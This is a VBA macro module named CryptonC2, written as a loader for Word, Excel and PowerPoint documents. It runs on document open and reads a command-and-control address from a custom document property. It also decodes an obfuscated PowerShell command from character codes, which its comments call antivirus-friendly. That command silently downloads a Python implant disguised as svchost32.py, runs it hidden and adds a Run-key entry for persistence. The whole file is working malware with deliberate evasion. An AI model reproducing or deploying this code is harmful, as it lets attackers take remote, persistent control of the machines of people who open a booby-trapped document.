Attribute VB_Name = "CryptonMod"
Option Explicit

' =====================================================
'  CryptonC2 - Makro Yukleyici (Word / Excel / PowerPoint)
'  Ozellik: C2 adresi dokumanin "CryptonC2" ozel ozelliginden
'  okunur; PowerShell komutu kaynakta METIN olarak yer almaz,
'  calisma aninda Chr() kodlarindan cozulur (AV dostu).
' =====================================================

Private ranFlag As Boolean

Private Function GetC2() As String
    On Error Resume Next
    Dim v As Variant
    v = ""
    v = ActiveDocument.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ThisWorkbook.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ActivePresentation.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    GetC2 = CStr(v)
End Function

Public Sub AutoOpen()
    CryptonRun
End Sub

Public Sub Workbook_Open()
    CryptonRun
End Sub

Public Sub Auto_Open()
    CryptonRun
End Sub

Public Sub OnSlideShowPageChange(ByVal Wn As Long)
    CryptonRun
End Sub

Public Sub CryptonRun()
    If ranFlag Then Exit Sub
    ranFlag = True
    On Error Resume Next
    Dim u As String
    u = GetC2()
    If Len(u) = 0 Then Exit Sub
    Dim sh As Object
    Set sh = CreateObject(StrReverse("llehS.tpircW"))
    sh.Run BuildCmd(u), 0, False
End Sub

Private Function BuildCmd(u As String) As String
    Dim codes As Variant
    codes = Array(112,111,119,101,114,115,104,101,108,108,32,45,119,32,104,105,100,100,101,110, _
         32,45,110,111,112,32,45,99,32,34,36,102,61,36,101,110,118,58,97,112, _
         112,100,97,116,97,43,39,92,115,118,99,104,111,115,116,51,50,46,112,121, _
         39,59,40,78,101,119,45,79,98,106,101,99,116,32,78,101,116,46,87,101, _
         98,67,108,105,101,110,116,41,46,68,111,119,110,108,111,97,100,70,105,108, _
         101,40,39,37,85,37,47,105,109,112,108,97,110,116,46,112,121,39,44,36, _
         102,41,59,36,112,121,61,40,71,101,116,45,67,111,109,109,97,110,100,32, _
         112,121,116,104,111,110,119,44,112,121,116,104,111,110,44,112,121,32,45,69, _
         114,114,111,114,65,99,116,105,111,110,32,83,105,108,101,110,116,108,121,67, _
         111,110,116,105,110,117,101,124,83,101,108,101,99,116,45,79,98,106,101,99, _
         116,32,45,70,105,114,115,116,32,49,41,46,83,111,117,114,99,101,59,105, _
         102,40,36,112,121,41,123,83,116,97,114,116,45,80,114,111,99,101,115,115, _
         32,36,112,121,32,40,91,99,104,97,114,93,51,52,43,36,102,43,91,99, _
         104,97,114,93,51,52,41,32,45,87,105,110,100,111,119,83,116,121,108,101, _
         32,72,105,100,100,101,110,125,59,83,101,116,45,73,116,101,109,80,114,111, _
         112,101,114,116,121,32,45,80,97,116,104,32,39,72,75,67,85,58,92,83, _
         111,102,116,119,97,114,101,92,77,105,99,114,111,115,111,102,116,92,87,105, _
         110,100,111,119,115,92,67,117,114,114,101,110,116,86,101,114,115,105,111,110, _
         92,82,117,110,39,32,45,78,97,109,101,32,39,67,114,121,112,116,111,110, _
         83,118,99,39,32,45,86,97,108,117,101,32,40,36,112,121,43,39,32,39, _
         43,91,99,104,97,114,93,51,52,43,36,102,43,91,99,104,97,114,93,51, _
         52,41,34)
    Dim i As Long, s As String
    s = ""
    For i = LBound(codes) To UBound(codes)
        s = s & Chr(codes(i))
    Next i
    BuildCmd = Replace(s, "%U%", u)
End Function
